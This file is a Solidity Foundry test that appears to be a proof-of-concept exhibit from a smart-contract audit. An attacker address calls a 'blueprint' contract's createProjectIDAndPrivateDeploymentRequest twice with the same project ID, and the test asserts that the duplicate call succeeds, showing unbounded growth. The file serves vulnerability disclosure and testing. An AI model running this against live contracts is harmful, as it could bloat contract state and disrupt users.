// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes32 pid = keccak256("attackProject");
        string memory proposal = "proposal";
        string memory url = "url";
        address worker = address(0xBEEF);

        vm.startPrank(attacker);
        blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, worker, url);

        bool secondOk;
        try blueprint.createProjectIDAndPrivateDeploymentRequest(pid, proposal, worker, url) {
            secondOk = true;
        } catch {
            secondOk = false;
        }
        vm.stopPrank();

        assertTrue(secondOk, "second private deployment request reverted; no unbounded growth");
    }
}
